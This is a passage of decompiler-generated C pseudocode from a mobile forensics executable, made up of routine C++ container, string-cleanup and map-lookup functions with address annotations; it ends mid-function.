/* [VA: 0x14042fcc0 | MOBILeditForensic.exe.c:689779] */
void FUN_14042fcc0(undefined8 param_1,undefined4 *param_2,undefined8 param_3,undefined8 *param_4)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)*param_4;
  *param_2 = *puVar1;
  *(undefined8 *)(param_2 + 2) = *(undefined8 *)(puVar1 + 2);
  FUN_140293c50((undefined8 *)(param_2 + 4),(undefined8 *)(puVar1 + 4));
  *(undefined8 *)(param_2 + 0xc) = 0;
  *(undefined8 *)(param_2 + 0xe) = 0;
  *(undefined8 *)(param_2 + 0x10) = 0;
  return;
}


/* [VA: 0x14042fd00 | MOBILeditForensic.exe.c:689796] */
void FUN_14042fd00(undefined8 param_1,undefined8 *param_2,undefined8 *param_3)

{
  longlong *plVar1;
  longlong *plVar2;
  
  FUN_140293c50(param_2,param_3);
  plVar2 = param_2 + 4;
  plVar1 = param_3 + 4;
  *(undefined1 *)(param_2 + 8) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch(*(undefined1 *)(param_3 + 8)) {
  case 0:
    *plVar2 = *plVar1;
    *(undefined1 *)(param_2 + 8) = 0;
    break;
  case 1:
    *plVar2 = *plVar1;
    *(undefined1 *)(param_2 + 8) = 1;
    break;
  case 2:
    FUN_140293c50(plVar2,plVar1);
    *(undefined1 *)(param_2 + 8) = 2;
    break;
  case 3:
    FUN_14041bf80(plVar2,0,plVar1);
    *(undefined1 *)(param_2 + 8) = 3;
    break;
  case 4:
    *(undefined1 *)(param_2 + 8) = 4;
  }
  return;
}


/* [VA: 0x14042fe50 | MOBILeditForensic.exe.c:689833] */
void FUN_14042fe50(undefined8 param_1,undefined4 *param_2,undefined4 *param_3,undefined8 param_4)

{
  longlong *plVar1;
  longlong lVar2;
  undefined4 *puVar3;
  
  *param_2 = *param_3;
  puVar3 = param_3;
  FUN_140293c50((undefined8 *)(param_2 + 2),(undefined8 *)(param_3 + 2));
  *(undefined1 *)(param_2 + 10) = *(undefined1 *)(param_3 + 10);
  plVar1 = (longlong *)(param_2 + 0xc);
  *plVar1 = 0;
  *(undefined8 *)(param_2 + 0xe) = 0;
  lVar2 = FUN_140e361a4(0x58);
  *(longlong *)lVar2 = lVar2;
  *(longlong *)(lVar2 + 8) = lVar2;
  *(longlong *)(lVar2 + 0x10) = lVar2;
  *(undefined2 *)(lVar2 + 0x18) = 0x101;
  *plVar1 = lVar2;
  FUN_140420320(plVar1,(longlong *)(param_3 + 0xc),puVar3,param_4);
  FUN_140293c50((undefined8 *)(param_2 + 0x10),(undefined8 *)(param_3 + 0x10));
  return;
}


/* [VA: 0x14042fef0 | MOBILeditForensic.exe.c:689860] */
void FUN_14042fef0(undefined8 param_1,undefined4 *param_2,undefined4 *param_3)

{
  undefined8 uVar1;
  longlong lVar2;
  
  *param_2 = *param_3;
  *(undefined8 *)(param_2 + 2) = 0;
  *(undefined8 *)(param_2 + 4) = 0;
  *(undefined8 *)(param_2 + 6) = 0;
  *(undefined8 *)(param_2 + 8) = 0;
  uVar1 = *(undefined8 *)(param_3 + 4);
  *(undefined8 *)(param_2 + 2) = *(undefined8 *)(param_3 + 2);
  *(undefined8 *)(param_2 + 4) = uVar1;
  uVar1 = *(undefined8 *)(param_3 + 8);
  *(undefined8 *)(param_2 + 6) = *(undefined8 *)(param_3 + 6);
  *(undefined8 *)(param_2 + 8) = uVar1;
  *(undefined8 *)(param_3 + 6) = 0;
  *(undefined8 *)(param_3 + 8) = 0xf;
  *(undefined1 *)(param_3 + 2) = 0;
  *(undefined1 *)(param_2 + 10) = *(undefined1 *)(param_3 + 10);
  *(undefined8 *)(param_2 + 0xc) = 0;
  *(undefined8 *)(param_2 + 0xe) = 0;
  lVar2 = FUN_140e361a4(0x58);
  *(longlong *)lVar2 = lVar2;
  *(longlong *)(lVar2 + 8) = lVar2;
  *(longlong *)(lVar2 + 0x10) = lVar2;
  *(undefined2 *)(lVar2 + 0x18) = 0x101;
  *(longlong *)(param_2 + 0xc) = lVar2;
  *(undefined8 *)(param_2 + 0xc) = *(undefined8 *)(param_3 + 0xc);
  *(longlong *)(param_3 + 0xc) = lVar2;
  uVar1 = *(undefined8 *)(param_2 + 0xe);
  *(undefined8 *)(param_2 + 0xe) = *(undefined8 *)(param_3 + 0xe);
  *(undefined8 *)(param_3 + 0xe) = uVar1;
  *(undefined8 *)(param_2 + 0x10) = 0;
  *(undefined8 *)(param_2 + 0x12) = 0;
  *(undefined8 *)(param_2 + 0x14) = 0;
  *(undefined8 *)(param_2 + 0x16) = 0;
  uVar1 = *(undefined8 *)(param_3 + 0x12);
  *(undefined8 *)(param_2 + 0x10) = *(undefined8 *)(param_3 + 0x10);
  *(undefined8 *)(param_2 + 0x12) = uVar1;
  uVar1 = *(undefined8 *)(param_3 + 0x16);
  *(undefined8 *)(param_2 + 0x14) = *(undefined8 *)(param_3 + 0x14);
  *(undefined8 *)(param_2 + 0x16) = uVar1;
  *(undefined8 *)(param_3 + 0x14) = 0;
  *(undefined8 *)(param_3 + 0x16) = 0xf;
  *(undefined1 *)(param_3 + 0x10) = 0;
  return;
}


/* [VA: 0x140430020 | MOBILeditForensic.exe.c:689912] */
void FUN_140430020(undefined8 param_1,longlong *param_2,longlong *param_3,undefined8 param_4)

{
  longlong lVar1;
  longlong *plVar2;
  
  *param_2 = 0;
  param_2[1] = 0;
  plVar2 = param_3;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_2 = lVar1;
  FUN_140420320(param_2,param_3,plVar2,param_4);
  return;
}


/* [VA: 0x1404300f0 | MOBILeditForensic.exe.c:689933] */
undefined4 * FUN_1404300f0(undefined4 *param_1,undefined4 *param_2,longlong *param_3)

{
  ulonglong *puVar1;
  ulonglong uVar2;
  undefined4 *puVar3;
  
  *param_1 = *param_2;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(param_2 + 4));
  puVar1 = (ulonglong *)(param_1 + 0xc);
  *puVar1 = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  *(undefined8 *)(param_1 + 0x10) = 0;
  uVar2 = (param_3[1] - *param_3) / 0x60;
  if (uVar2 != 0) {
    if (0x2aaaaaaaaaaaaaa < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    FUN_14043aa20(puVar1,uVar2);
    puVar3 = FUN_14042a1d0((undefined1 *)*param_3,(undefined1 *)param_3[1],(undefined4 *)*puVar1,
                           puVar1);
    *(undefined4 **)(param_1 + 0xe) = puVar3;
  }
  return param_1;
}


/* [VA: 0x1404301b0 | MOBILeditForensic.exe.c:689963] */
undefined4 * FUN_1404301b0(undefined4 *param_1,undefined8 param_2,undefined8 *param_3)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)*param_3;
  *param_1 = *puVar1;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(puVar1 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(puVar1 + 4));
  *(undefined8 *)(param_1 + 0xc) = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  *(undefined8 *)(param_1 + 0x10) = 0;
  return param_1;
}


/* [VA: 0x1404301f0 | MOBILeditForensic.exe.c:689980] */
undefined8 * FUN_1404301f0(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  longlong *plVar2;
  
  FUN_140293c50(param_1,param_2);
  plVar1 = param_1 + 4;
  plVar2 = param_2 + 4;
  *(undefined1 *)(param_1 + 8) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch(*(undefined1 *)(param_2 + 8)) {
  case 0:
    *plVar1 = *plVar2;
    *(undefined1 *)(param_1 + 8) = 0;
    break;
  case 1:
    *plVar1 = *plVar2;
    *(undefined1 *)(param_1 + 8) = 1;
    break;
  case 2:
    FUN_140293c50(plVar1,plVar2);
    *(undefined1 *)(param_1 + 8) = 2;
    break;
  case 3:
    FUN_14041bf80(plVar1,0,plVar2);
    *(undefined1 *)(param_1 + 8) = 3;
    break;
  case 4:
    *(undefined1 *)(param_1 + 8) = 4;
  }
  return param_1;
}


/* [VA: 0x1404302b0 | MOBILeditForensic.exe.c:690017] */
undefined4 * FUN_1404302b0(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  param_1[2] = param_2[2];
  *(undefined8 *)(param_1 + 4) = *(undefined8 *)(param_2 + 4);
  FUN_140293c50((undefined8 *)(param_1 + 6),(undefined8 *)(param_2 + 6));
  return param_1;
}


/* [VA: 0x1404302f0 | MOBILeditForensic.exe.c:690029] */
undefined4 * FUN_1404302f0(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  param_1[2] = param_2[2];
  *(undefined8 *)(param_1 + 4) = *(undefined8 *)(param_2 + 4);
  FUN_140293c50((undefined8 *)(param_1 + 6),(undefined8 *)(param_2 + 6));
  return param_1;
}


/* [VA: 0x140430330 | MOBILeditForensic.exe.c:690041] */
undefined4 * FUN_140430330(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  FUN_140293c50((undefined8 *)(param_1 + 2),(undefined8 *)(param_2 + 2));
  return param_1;
}


/* [VA: 0x140430360 | MOBILeditForensic.exe.c:690051] */
undefined4 * FUN_140430360(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(param_2 + 4));
  return param_1;
}


/* [VA: 0x140430390 | MOBILeditForensic.exe.c:690062] */
undefined4 *
FUN_140430390(undefined4 *param_1,undefined4 *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong *plVar1;
  longlong lVar2;
  
  *param_1 = *param_2;
  FUN_140293c50((undefined8 *)(param_1 + 2),(undefined8 *)(param_2 + 2));
  *(undefined1 *)(param_1 + 10) = *(undefined1 *)(param_2 + 10);
  plVar1 = (longlong *)(param_1 + 0xc);
  *plVar1 = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  lVar2 = FUN_140e361a4(0x58);
  *(longlong *)lVar2 = lVar2;
  *(longlong *)(lVar2 + 8) = lVar2;
  *(longlong *)(lVar2 + 0x10) = lVar2;
  *(undefined2 *)(lVar2 + 0x18) = 0x101;
  *plVar1 = lVar2;
  FUN_140420320(plVar1,(longlong *)(param_2 + 0xc),param_3,param_4);
  FUN_140293c50((undefined8 *)(param_1 + 0x10),(undefined8 *)(param_2 + 0x10));
  return param_1;
}


/* [VA: 0x140430430 | MOBILeditForensic.exe.c:690088] */
undefined4 * FUN_140430430(undefined4 *param_1,undefined4 *param_2)

{
  undefined8 uVar1;
  longlong lVar2;
  
  *param_1 = *param_2;
  *(undefined8 *)(param_1 + 2) = 0;
  *(undefined8 *)(param_1 + 4) = 0;
  *(undefined8 *)(param_1 + 6) = 0;
  *(undefined8 *)(param_1 + 8) = 0;
  uVar1 = *(undefined8 *)(param_2 + 4);
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  *(undefined8 *)(param_1 + 4) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 8);
  *(undefined8 *)(param_1 + 6) = *(undefined8 *)(param_2 + 6);
  *(undefined8 *)(param_1 + 8) = uVar1;
  *(undefined8 *)(param_2 + 6) = 0;
  *(undefined8 *)(param_2 + 8) = 0xf;
  *(undefined1 *)(param_2 + 2) = 0;
  *(undefined1 *)(param_1 + 10) = *(undefined1 *)(param_2 + 10);
  *(undefined8 *)(param_1 + 0xc) = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  lVar2 = FUN_140e361a4(0x58);
  *(longlong *)lVar2 = lVar2;
  *(longlong *)(lVar2 + 8) = lVar2;
  *(longlong *)(lVar2 + 0x10) = lVar2;
  *(undefined2 *)(lVar2 + 0x18) = 0x101;
  *(longlong *)(param_1 + 0xc) = lVar2;
  *(undefined8 *)(param_1 + 0xc) = *(undefined8 *)(param_2 + 0xc);
  *(longlong *)(param_2 + 0xc) = lVar2;
  uVar1 = *(undefined8 *)(param_1 + 0xe);
  *(undefined8 *)(param_1 + 0xe) = *(undefined8 *)(param_2 + 0xe);
  *(undefined8 *)(param_2 + 0xe) = uVar1;
  *(undefined8 *)(param_1 + 0x10) = 0;
  *(undefined8 *)(param_1 + 0x12) = 0;
  *(undefined8 *)(param_1 + 0x14) = 0;
  *(undefined8 *)(param_1 + 0x16) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x12);
  *(undefined8 *)(param_1 + 0x10) = *(undefined8 *)(param_2 + 0x10);
  *(undefined8 *)(param_1 + 0x12) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x16);
  *(undefined8 *)(param_1 + 0x14) = *(undefined8 *)(param_2 + 0x14);
  *(undefined8 *)(param_1 + 0x16) = uVar1;
  *(undefined8 *)(param_2 + 0x14) = 0;
  *(undefined8 *)(param_2 + 0x16) = 0xf;
  *(undefined1 *)(param_2 + 0x10) = 0;
  return param_1;
}


/* [VA: 0x140430520 | MOBILeditForensic.exe.c:690140] */
undefined8 * FUN_140430520(undefined8 *param_1,undefined8 param_2,undefined8 *param_3)

{
  FUN_140293c50(param_1,param_3);
  return param_1;
}


/* [VA: 0x1404305d0 | MOBILeditForensic.exe.c:690149] */
longlong * FUN_1404305d0(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  FUN_140420320(param_1,param_2,param_3,param_4);
  return param_1;
}


/* [VA: 0x140430630 | MOBILeditForensic.exe.c:690168] */
void FUN_140430630(undefined8 *param_1,undefined8 *param_2)

{
  int *piVar1;
  undefined8 local_18;
  undefined8 uStack_10;
  
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_18 = *param_2;
  uStack_10 = param_2[1];
  FUN_140435b60(param_1,&local_18);
  return;
}


/* [VA: 0x140430670 | MOBILeditForensic.exe.c:690189] */
void FUN_140430670(undefined8 param_1,longlong param_2)

{
  FUN_14043e3e0((longlong *)(param_2 + 0x30));
  FUN_1404371b0(param_2);
  return;
}


/* [VA: 0x140430690 | MOBILeditForensic.exe.c:690199] */
void FUN_140430690(undefined8 param_1,longlong *param_2)

{
  void *pvVar1;
  void *pvVar2;
  
  FUN_1404369e0(param_2 + 4);
  if (0xf < (ulonglong)param_2[3]) {
    pvVar1 = (void *)*param_2;
    pvVar2 = pvVar1;
    if ((0xfff < param_2[3] + 1U) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
  }
  param_2[2] = 0;
  param_2[3] = 0xf;
  *(undefined1 *)param_2 = 0;
  return;
}


/* [VA: 0x140430740 | MOBILeditForensic.exe.c:690225] */
void FUN_140430740(undefined8 param_1,longlong *param_2)

{
  void *pvVar1;
  void *pvVar2;
  
  if (0xf < (ulonglong)param_2[3]) {
    pvVar1 = (void *)*param_2;
    pvVar2 = pvVar1;
    if ((0xfff < param_2[3] + 1U) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
  }
  param_2[2] = 0;
  param_2[3] = 0xf;
  *(undefined1 *)param_2 = 0;
  return;
}


/* [VA: 0x1404307c0 | MOBILeditForensic.exe.c:690250] */
void FUN_1404307c0(undefined8 param_1,longlong *param_2)

{
  FUN_1403e9060(param_2,param_2,*(longlong **)(*param_2 + 8));
  thunk_FUN_140e3676c((void *)*param_2);
  return;
}


/* [VA: 0x1404307f0 | MOBILeditForensic.exe.c:690260] */
void FUN_1404307f0(longlong param_1)

{
  FUN_14043e3e0((longlong *)(param_1 + 0x30));
  FUN_1404371b0(param_1);
  return;
}


/* [VA: 0x140430810 | MOBILeditForensic.exe.c:690270] */
void FUN_140430810(longlong *param_1)

{
  void *pvVar1;
  void *pvVar2;
  
  FUN_1404369e0(param_1 + 4);
  if (0xf < (ulonglong)param_1[3]) {
    pvVar1 = (void *)*param_1;
    pvVar2 = pvVar1;
    if ((0xfff < param_1[3] + 1U) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
  }
  param_1[2] = 0;
  param_1[3] = 0xf;
  *(undefined1 *)param_1 = 0;
  return;
}


/* [VA: 0x1404308c0 | MOBILeditForensic.exe.c:690296] */
void FUN_1404308c0(longlong *param_1)

{
  void *pvVar1;
  void *pvVar2;
  
  if (0xf < (ulonglong)param_1[3]) {
    pvVar1 = (void *)*param_1;
    pvVar2 = pvVar1;
    if ((0xfff < param_1[3] + 1U) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
  }
  param_1[2] = 0;
  param_1[3] = 0xf;
  *(undefined1 *)param_1 = 0;
  return;
}


/* [VA: 0x140430940 | MOBILeditForensic.exe.c:690321] */
void FUN_140430940(longlong *param_1)

{
  FUN_1403e9060(param_1,param_1,*(longlong **)(*param_1 + 8));
  thunk_FUN_140e3676c((void *)*param_1);
  return;
}


/* [VA: 0x140430a20 | MOBILeditForensic.exe.c:690331] */
undefined8 * FUN_140430a20(longlong *param_1,undefined8 *param_2,undefined4 *param_3)

{
  longlong lVar1;
  longlong *plVar2;
  longlong *plVar3;
  uint uVar4;
  longlong *local_48;
  longlong *plStack_40;
  longlong *local_38;
  uint uStack_30;
  undefined4 uStack_2c;
  
  lVar1 = *param_1;
  uVar4 = 0;
  plStack_40 = (longlong *)0x0;
  local_48 = param_1;
  plVar2 = (longlong *)FUN_140e361a4(0x58);
  *(undefined4 *)(plVar2 + 4) = *param_3;
  *(undefined4 *)(plVar2 + 5) = param_3[2];
  plVar2[6] = *(longlong *)(param_3 + 4);
  plStack_40 = plVar2;
  FUN_140293c50(plVar2 + 7,(undefined8 *)(param_3 + 6));
  *plVar2 = lVar1;
  plVar2[1] = lVar1;
  plVar2[2] = lVar1;
  *(undefined2 *)(plVar2 + 3) = 0;
  local_38 = *(longlong **)(*param_1 + 8);
  if (*(char *)((longlong)local_38 + 0x19) == '\0') {
    plVar3 = local_38;
    do {
      local_38 = plVar3;
      if (*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4)) {
        plVar3 = (longlong *)*local_38;
      }
      else {
        plVar3 = (longlong *)local_38[2];
      }
    } while (*(char *)((longlong)plVar3 + 0x19) == '\0');
    uVar4 = (uint)(*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4));
  }
  uStack_30 = uVar4;
  if (param_1[1] != 0x2e8ba2e8ba2e8ba) {
    plStack_40 = (longlong *)CONCAT44(uStack_2c,uVar4);
    local_48 = local_38;
    plVar2 = FUN_14043d070(param_1,(longlong *)&local_48,plVar2);
    *param_2 = plVar2;
    *(undefined1 *)(param_2 + 1) = 1;
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14010ca90();
}


/* [VA: 0x140430b30 | MOBILeditForensic.exe.c:690387] */
undefined8 * FUN_140430b30(longlong *param_1,undefined8 *param_2,undefined4 *param_3)

{
  longlong lVar1;
  longlong *plVar2;
  longlong *plVar3;
  uint uVar4;
  longlong *local_48;
  longlong *plStack_40;
  longlong *local_38;
  uint uStack_30;
  undefined4 uStack_2c;
  
  lVar1 = *param_1;
  uVar4 = 0;
  plStack_40 = (longlong *)0x0;
  local_48 = param_1;
  plVar2 = (longlong *)FUN_140e361a4(0x58);
  *(undefined4 *)(plVar2 + 4) = *param_3;
  *(undefined4 *)(plVar2 + 5) = param_3[2];
  plVar2[6] = *(longlong *)(param_3 + 4);
  plStack_40 = plVar2;
  FUN_140293c50(plVar2 + 7,(undefined8 *)(param_3 + 6));
  *plVar2 = lVar1;
  plVar2[1] = lVar1;
  plVar2[2] = lVar1;
  *(undefined2 *)(plVar2 + 3) = 0;
  local_38 = *(longlong **)(*param_1 + 8);
  if (*(char *)((longlong)local_38 + 0x19) == '\0') {
    plVar3 = local_38;
    do {
      local_38 = plVar3;
      if (*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4)) {
        plVar3 = (longlong *)*local_38;
      }
      else {
        plVar3 = (longlong *)local_38[2];
      }
    } while (*(char *)((longlong)plVar3 + 0x19) == '\0');
    uVar4 = (uint)(*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4));
  }
  uStack_30 = uVar4;
  if (param_1[1] != 0x2e8ba2e8ba2e8ba) {
    plStack_40 = (longlong *)CONCAT44(uStack_2c,uVar4);
    local_48 = local_38;
    plVar2 = FUN_14043d070(param_1,(longlong *)&local_48,plVar2);
    *param_2 = plVar2;
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14010ca90();
}


/* [VA: 0x140430c40 | MOBILeditForensic.exe.c:690442] */
longlong * FUN_140430c40(longlong *param_1,longlong *param_2,uint *param_3,longlong *param_4)

{
  longlong local_18;
  undefined1 local_10;
  
  FUN_140420e40(param_1,&local_18,param_3,param_4);
  *param_2 = local_18;
  *(undefined1 *)(param_2 + 1) = local_10;
  return param_2;
}


/* [VA: 0x140430c70 | MOBILeditForensic.exe.c:690456] */
void FUN_140430c70(longlong *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  
  plVar1 = (longlong *)param_1[1];
  if (plVar1 != (longlong *)param_1[2]) {
    FUN_140293c50(plVar1,param_2);
    param_1[1] = param_1[1] + 0x20;
    return;
  }
  FUN_14030de90(param_1,plVar1,param_2);
  return;
}


/* [VA: 0x140430e30 | MOBILeditForensic.exe.c:690473] */
void * FUN_140430e30(void *param_1,int param_2,byte *param_3)

{
  if (0 < param_2) {
    memset(param_1,(uint)*param_3,(longlong)param_2);
    return (void *)((longlong)param_2 + (longlong)param_1);
  }
  return param_1;
}


/* [VA: 0x140430e70 | MOBILeditForensic.exe.c:690485] */
void * FUN_140430e70(void *param_1,uint param_2,byte *param_3)

{
  if (param_2 != 0) {
    memset(param_1,(uint)*param_3,(ulonglong)param_2);
    return (void *)((ulonglong)param_2 + (longlong)param_1);
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140430f00 | MOBILeditForensic.exe.c:690499] */
undefined8 * FUN_140430f00(undefined8 *param_1,longlong *param_2,undefined8 *param_3)

{
  undefined1 auStack_78 [32];
  ulonglong local_58;
  undefined8 *puStack_50;
  longlong local_38;
  longlong lStack_30;
  undefined8 local_28;
  undefined8 local_20;
  ulonglong local_18;
  
  local_18 = DAT_143526600 ^ (ulonglong)auStack_78;
  local_20 = *param_3;
  local_28 = 0x3000000000000000;
  puStack_50 = &local_28;
  local_58 = 1;
  local_38 = *param_2;
  lStack_30 = param_2[1];
  FUN_140433830(param_1,&local_38,&local_58);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140430f80 | MOBILeditForensic.exe.c:690526] */
undefined8 *
FUN_140430f80(undefined8 *param_1,longlong *param_2,undefined4 *param_3,undefined8 *param_4,
             undefined8 *param_5)

{
  undefined1 auStack_98 [32];
  ulonglong local_78;
  undefined8 *puStack_70;
  longlong local_58;
  longlong lStack_50;
  undefined8 local_48;
  undefined8 local_40;
  undefined8 local_38;
  undefined4 local_30;
  undefined8 local_2c;
  undefined8 *local_24;
  undefined8 uStack_1c;
  ulonglong local_10;
  
  local_10 = DAT_143526600 ^ (ulonglong)auStack_98;
  local_30 = *param_3;
  local_48 = 0x2000000000000000;
  local_2c = *param_4;
  local_40 = 0x3000000000000004;
  local_24 = param_5;
  if (0xf < (ulonglong)param_5[3]) {
    local_24 = (undefined8 *)*param_5;
  }
  uStack_1c = param_5[2];
  local_38 = 0xc00000000000000c;
  puStack_70 = &local_48;
  local_78 = 3;
  local_58 = *param_2;
  lStack_50 = param_2[1];
  FUN_140433830(param_1,&local_58,&local_78);
  return param_1;
}


/* [VA: 0x1404317d0 | MOBILeditForensic.exe.c:690566] */
undefined8 FUN_1404317d0(longlong *param_1,undefined8 *param_2,undefined8 param_3,longlong *param_4)

{
  longlong *plVar1;
  char cVar2;
  undefined8 *puVar3;
  undefined8 uVar4;
  
  puVar3 = FUN_140441180(param_1,param_2);
  if ((puVar3 != (undefined8 *)0x0) && (*(char *)(puVar3 + 4) == '\x03')) {
    plVar1 = (longlong *)param_4[7];
    if (plVar1 == (longlong *)0x0) {
                    // WARNING: Subroutine does not return
      std::_Xbad_function_call();
    }
    cVar2 = (**(code **)(*plVar1 + 0x10))(plVar1,puVar3);
    if (cVar2 != '\0') {
      uVar4 = 1;
      goto LAB_140431810;
    }
  }
  uVar4 = 0;
LAB_140431810:
  plVar1 = (longlong *)param_4[7];
  if (plVar1 != (longlong *)0x0) {
    (**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
    param_4[7] = 0;
  }
  return uVar4;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140431850 | MOBILeditForensic.exe.c:690601] */
ulonglong FUN_140431850(longlong *param_1,undefined8 *param_2,longlong *param_3,longlong *param_4)

{
  longlong *plVar1;
  longlong *plVar2;
  void *pvVar3;
  undefined1 auStack_68 [32];
  longlong *local_48;
  void *local_40 [3];
  ulonglong local_28;
  ulonglong local_20;
  
  local_20 = DAT_143526600 ^ (ulonglong)auStack_68;
  local_48 = param_4;
  plVar1 = FUN_140441180(param_1,param_2);
  plVar2 = plVar1;
  if ((plVar1 != (longlong *)0x0) && ((char)plVar1[4] == '\x03')) {
    plVar2 = (longlong *)param_4[7];
    if (plVar2 == (longlong *)0x0) {
                    // WARNING: Subroutine does not return
      std::_Xbad_function_call();
    }
    plVar2 = (longlong *)(**(code **)(*plVar2 + 0x10))(plVar2,plVar1);
    if ((char)plVar2 != '\0') {
      if (param_3 != (longlong *)0x0) {
        plVar2 = FUN_140482640(local_40,plVar1);
        plVar2 = FUN_14030e920(param_3,plVar2);
        if (0xf < local_28) {
          pvVar3 = local_40[0];
          if ((0xfff < local_28 + 1) &&
             (pvVar3 = *(void **)((longlong)local_40[0] + -8),
             0x1f < (ulonglong)((longlong)local_40[0] + (-8 - (longlong)pvVar3)))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          plVar2 = (longlong *)thunk_FUN_140e3676c(pvVar3);
        }
      }
      plVar1 = (longlong *)param_4[7];
      if (plVar1 != (longlong *)0x0) {
        plVar2 = (longlong *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
        param_4[7] = 0;
      }
      return CONCAT71((int7)((ulonglong)plVar2 >> 8),1);
    }
  }
  plVar1 = (longlong *)param_4[7];
  if (plVar1 != (longlong *)0x0) {
    plVar2 = (longlong *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
    param_4[7] = 0;
  }
  return (ulonglong)plVar2 & 0xffffffffffffff00;
}


/* [VA: 0x140431960 | MOBILeditForensic.exe.c:690657] */
undefined4 FUN_140431960(longlong *param_1,uint param_2)

{
  char cVar1;
  char cVar2;
  uint uVar3;
  undefined8 *puVar4;
  undefined8 *puVar5;
  undefined8 *puVar6;
  undefined8 *puVar7;
  undefined8 *puVar8;
  
  uVar3 = param_2 & 0xf0000000;
  if (uVar3 < 0x50000001) {
    if (uVar3 != 0x50000000) {
      if ((uVar3 + 0xf0000000 & 0xcfffffff) != 0) {
        return 0;
      }
      puVar7 = (undefined8 *)*param_1;
      puVar6 = (undefined8 *)puVar7[1];
      cVar1 = *(char *)((longlong)puVar6 + 0x19);
      puVar4 = puVar7;
      puVar8 = puVar6;
      cVar2 = cVar1;
      while (cVar2 == '\0') {
        if (*(uint *)(puVar8 + 4) < param_2) {
          puVar5 = (undefined8 *)puVar8[2];
          puVar8 = puVar4;
        }
        else {
          puVar5 = (undefined8 *)*puVar8;
        }
        puVar4 = puVar8;
        puVar8 = puVar5;
        cVar2 = *(char *)((longlong)puVar5 + 0x19);
      }
      if (*(char *)((longlong)puVar4 + 0x19) != '\0') {
        return DAT_1434e8b58;
      }
      puVar8 = puVar7;
      if (param_2 < *(uint *)(puVar4 + 4)) {
        return DAT_1434e8b58;
      }
      while (cVar1 == '\0') {
        if (*(uint *)(puVar6 + 4) < param_2) {
          puVar4 = (undefined8 *)puVar6[2];
          puVar6 = puVar8;
        }
        else {
          puVar4 = (undefined8 *)*puVar6;
        }
        puVar8 = puVar6;
        puVar6 = puVar4;
        cVar1 = *(char *)((longlong)puVar4 + 0x19);
      }
